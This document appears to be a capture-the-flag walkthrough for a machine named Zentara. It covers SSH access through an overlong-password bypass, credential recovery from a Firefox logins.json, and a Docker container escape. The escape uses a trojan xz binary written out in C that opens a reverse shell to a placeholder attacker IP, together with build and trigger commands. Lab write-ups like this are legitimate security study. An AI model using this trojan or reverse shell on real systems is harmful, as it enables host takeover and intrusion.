<h1> User Flag </h1>
The provided IP for this instance is 10.129.230.201

1.  We start with the ol' reliable `nmap` with option -A for more details:
    `nmap -A 10.129.230.201`
    result:
    ```
    PORT   STATE SERVICE VERSION
    22/tcp open  ssh     OpenSSH 10.6 (protocol 2.0)
    80/tcp open  http    nginx 1.24.0 (Ubuntu)
    |_http-title: Site doesn't have a title (text/html; charset=utf-8).
    |_http-server-header: nginx/1.24.0 (Ubuntu)
    | http-auth: 
    | HTTP/1.1 401 UNAUTHORIZED\x0D
    |_  Basic realm=Zentara
    Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel>7
    ```

2.  We try the HTTP route, immediately we are prompted with authentication. We try some quick bruteforcing which leads to nowhere. Before using more tools we do some quick research on this verison of nginx (1.24.0), no relevant vulnerabilities. We turn to SSH for now.

3.  One quick research on OpenSSH 10.6p2 vulnerabilities and we stumble upon CVE-2026-123158 aka SSHole. In short, with the right conditions, we can log into ssh by sending a password that is over 256 bytes. After trying some common usernames we get in with 'alpine':
    `ssh alpine@10.129.230.201`, the vulnerability is specifically on alpine + musl - PAM after all.

4.  Now that we are in it's time for some reconing.
    Using `ls -la` and `cd` a bunch we end up at '~/.mozilla/firefox/zentara.default', here we have a 'logins.json' file.
    `cat logins.json' gives us:
    ```
    {"nextId":2,"logins":[{"id":1,"hostname":"http://172.17.0.1","httpRealm":"Zentara","formActionOrigin":null,"usernameField":"","passwordField":"","encryptedUsername":"Ym9i","encryptedPassword":"Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==","guid":"{a1b2c3d4-e5f6-7890-abcd-ef1234567890}","encType":0,"timeCreated":1730000000000,"timeLastUsed":1730900000000,"timePasswordChanged":1730000000000,"timesUsed":14}],"potentiallyVulnerablePasswords":[],"dismissedBreachAlertsByLoginGUID":{},"version":3}
    ```
    The encryptedUsername and encryptedPassword are money.
    We simply decode with base64:
    ```
    echo Ym9i | base64 -d
    echo Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ= | base 64 -d
    ```
    username: bob
    password: CorrectHorseBatteryStaple

5.  We can try those credentials with ssh `ssh bob@10.129.230.201`.
    Once logged into bob account we can now retrieve the user flag:
    `cat user.txt`<br>
    c2c7f110d0651d99c5fb2d544fb01e92<br>
    Good job !

    <h1> ROOT FLAG </h1>

6.  We log into the previously discovered site using the same credentials. It seems to be an AI chat platform.<br>
    We roam around the site and we end up at /status endpoint, we learn that this service runs inside a docker container and that the docker version is 29.5.0 <br>
    Some more roaming and there are two endpoints that allow user input, specifically file uploading, /files and /deploy.<br>
    /deploy looks interesting as there is a notice talking about server-side decompression:<br>
    > "Archives are decompressed and extracted server-side by the container engine. xz-compressed archives provide the best compression ratio but take longer to process than gzip"<br>
    
    We search the web for a vulnerability about archive decompression and <b>bingo!</b> CVE-2026-41567.

7.  Basically, compressed archive are decompressed server-side by the docker daemon, but because of an incorrect order of operations the decompression binaries used are from the container's filesystem rather than the host's. That means we have to create a trojan, overwrite the binary of 'xz' with malicious behaviour:

```
    #include <stdio.h>
    #include <stdlib.h>
    #include <unistd.h>
    #include <sys/mount.h>
    int main(int argc, char *argv[])
    {
      mount("proc", "/proc", "proc", 0, NULL);
      chroot("/proc/1/root");
      chdir("/");
      execl("/bin/bash", "bash", "-c",
      "bash -i >& /dev/tcp/{ATTACKER_IP}/4444 0>&1", NULL);
      return 1;
    }
```
This trojan is our container escape route, this malicious code will be executed by the docker daemon on the HOST (outside the container).<br>
    - With mount we make sure /proc exists<br>
    - With chroot we change the current process' Alpine container root filesystem to the HOST's root filesystem as the location of our reverse shell <b>(ESCAPE ROUTE)</b>.<br>
    - With chdir we change the current process's working directory<br>
    - Finally with execl we start the reverse shell.

8.  We compile and package our trojan:
    ```
    gcc -static -o xz xz.c
    mkdir -p pkg/usr/bin
    cp xz pkg/usr/bin/xz
    cd pkg && tar cf ../plant.tar usr/bin/xz
    cd ..
    ```
9.  Open a listener with 'nc' in another window and deploy the trojan at '/' using the /deploy endpoint.

10. Trigger the trojan by deploying another xz-compressed file:
    `echo x > t && tar cf - t | xz > trigger.tar.xz`
    Deploy that .tar.xz and watch the listener

11. We are in !
    ```
    cd root
    cat root.txt
    ```
    30859e501915e1b7bdaeeba6b2b99dab

    Done and dusted.
